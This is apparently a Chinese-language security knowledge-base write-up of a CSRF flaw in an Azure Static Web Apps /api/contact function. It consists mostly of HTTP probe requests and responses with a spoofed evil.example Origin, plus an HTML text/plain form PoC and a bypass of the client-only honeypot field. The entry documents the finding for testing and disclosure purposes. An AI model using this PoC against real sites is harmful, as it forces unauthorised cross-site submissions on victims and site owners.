# Azure Static Web Apps 函数 `/api/contact`：无 Origin/Referer/CSRF，且接受 text/plain 简单请求

> 归类：auth-bypass（请求来源校验缺失 / 跨站动作驱动）。vuln_class 原始记为 csrf。
> 关联：同主体 partner 主机 `/api/health` 的匿名动作分发器同型缺陷（kb 条目 `anonymous-action-dispatcher-health-missing-origin-content-ty`）——说明该主体「SWA 函数不校验 Origin/Referer」是跨主机的系统性缺陷，而非单点配置疏漏。

## 一句话结论

`/api/contact` 是 SWA 上真实注册的后端函数，本身匿名可用；服务端**不校验 `Origin` / `Referer`、没有 CSRF token**，并接受 **`text/plain`**（CORS 简单请求类型，浏览器不发预检）与**无 `Content-Type`** 两种跨站形态。
⇒ 任意第三方页面可在无预检下，让受害者浏览器把合法 JSON POST 送达目标，静默写入 CRM 线索 / 触发通知通道。
前端唯一防机器人手段是**客户端**蜜罐字段 `website2`，直接构造请求即跳过。

## 前置条件

- 零账号、零 Cookie、零 token（该函数本身匿名可用）。
- 只需一个可托管的第三方页面（任意域）或诱导受害者访问。
- `text/plain` / `application/x-www-form-urlencoded` 属 CORS 简单类型 ⇒ 浏览器**不会**发预检；`application/json` 会触发预检，浏览器侧就断了。
- `curl` 必须 `--noproxy '*'` 直连（走本机或平台代理会得到被改写/拦截的响应，是本类判定最常见的假阴性）。
- 串行 ≥1s；只做最小动作验证，不做批量/频次试探（避免把 CSRF 验证做成 DoS）。

## 步骤 0：先确立「函数真的存在」（SWA 关键，别被 SPA 兜底骗）

```http
POST /api/zzq9x7k2 HTTP/2
Host: www.<domain>
User-Agent: <浏览器 UA>
```
```
HTTP/2 404
content-length: 0
（无 content-type）
```

```http
GET /api/contact HTTP/2
Host: www.<domain>
```
```
HTTP/2 404
content-length: 0
```
（方法区分：GET 不存在，只有 POST 注册）

```http
POST /api/contact HTTP/2
Host: www.<domain>
Content-Type: application/json

{"email":"zzq-probe@example.invalid","name":"QA Test"}
```
```
HTTP/2 200
content-type: application/json; charset=utf-8
cache-control: no-store
content-length: 16

{"ok":true}
```

判读：随机路径 `404 + 0B + 无 content-type` 是 SWA 函数层的空 404，与真实函数的 `200 + application/json` 形成硬对照 ⇒ `/api/contact` 是真实后端函数，不是 SPA 兜底页。**不要**用状态码单指标判定 SWA 的路径是否存在。

## 步骤 1（决定性）：跨站简单请求被完整接受

```http
POST /api/contact HTTP/2
Host: www.<domain>
Content-Type: text/plain
Origin: https://evil.example
Referer: https://evil.example/poc.html

{"email":"zzq-probe@example.invalid","name":"QA Test"}
```
```
HTTP/2 200
content-type: application/json; charset=utf-8
content-length: 16

{"ok":true}
```
响应头**没有任何 `Access-Control-*`** ⇒ 跨站可「发」不可「读」；但写动作不需要读回响应，**不影响利用**。

## 步骤 2（阴性对照，最关键）：证明体被真实解析

同一 `Content-Type: text/plain` + 同一恶意 `Origin`，body 只缺 `name`：

```json
{"email":"zzq-probe@example.invalid"}
```
```
HTTP/2 400
content-type: application/json; charset=utf-8
content-length: 55

{"ok":false,"error":"Please enter your name."}
```

分叉完全由 body 内容决定 ⇒ `text/plain` 请求体**确实进入真实业务校验流程**，排除「无条件 200 / 静态桩」。这一发是本条成立的硬证据，换目标必做。

## 步骤 3：另一种简单形态（无 Content-Type）同样放行

```
POST /api/contact  Content-Type: (空)  Origin: https://evil.example
body: {"email":"...","name":"QA Test"}
→ 200 / 16B {"ok":true}
```
⇒ 暴露面不依赖特定 Content-Type。

## 步骤 4：无 Origin / 无 Referer 同样 200

⇒ 不只是「Origin 校验漏了」，是**彻底没有 CSRF token**。

## 步骤 5：前端蜜罐只在前端

前端 bundle 中可见：
```js
// POST to our own endpoint (stored in Azure + raised as a CRM lead)
form.querySelector('input[name="website2"]')
```
服务端不校验 `website2`：
```
POST /api/contact  application/json
{"email":"...","name":"QA Test","website2":"http://bot.example"}
→ 200 / 16B {"ok":true}
```

## 浏览器侧 PoC（text/plain 表单不触发预检）

```html
<form action="https://www.<domain>/api/contact" method="POST" enctype="text/plain">
  <input name='{"email":"victim@example.invalid","name":"QA","pad":"' value='"}'>
</form>
```
提交后请求体 = `{"email":"victim@example.invalid","name":"QA","pad":"="}` —— 合法 JSON，无需任何脚本。

## 判据表

| 观测 | 结论 |
|---|---|
| `POST /api/contact` + text/plain + 恶意 Origin → 200 / 16B `{"ok":true}`，无 `Access-Control-*` | 跨站无预检驱动成立 |
| 同形态缺 `name` → 400 / 55B `Please enter your name.` | 体被真实解析、业务逻辑真执行（排除无条件 200） |
| 无 Content-Type / 无 Origin / 无 Referer 均 200 | 无 Content-Type 白名单、无 CSRF token |
| 随机路径 POST → 404 / 0B / 无 content-type | 函数存在性基线成立，非 SPA 兜底 |
| `website2` 填 bot 值仍 200 | 蜜罐仅客户端，服务端不校验 |

## 影响边界（已证实 / 未证实，必须分开写）

**已证实**：服务端接受并执行该跨站简单请求的业务逻辑（400 分叉为硬对照）；`text/plain` 不触发预检，任意第三方页面可把该跨站 POST 实际送达目标。

**未证实（不要写进结论）**：是否真向目标邮箱投递通知、是否真写入 Azure 表 / CRM（HTTP 层无回显）；未做任何批量/频次测试（约束禁止 DoS，故不测限速）。首次合法提交 1.36s vs 后续 0.40–0.75s 的时间侧信道只是弱信号。

## 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| 走代理后 403/000 或 body 被改写 | 必须 `curl --noproxy '*'` 直连 |
| 用 GET 或随机路径判「接口不存在」 | SWA 函数层对未注册路径统一 404/0B，且只对 POST 注册；必须用合法 POST 作阳性对照 |
| 用 `application/json` 打浏览器 PoC | 会触发 CORS 预检，浏览器侧就断了；用 `text/plain` 或表单 |
| 缺 `name` 时没出现 400 | 说明没打到真实函数（可能是 CDN/边缘桩或转发了别的路由） |
| 拿状态码当唯一判据 | SWA 未匹配路径可能 302/200 兜底；以 content-type + 体积 + 业务语义三量判读 |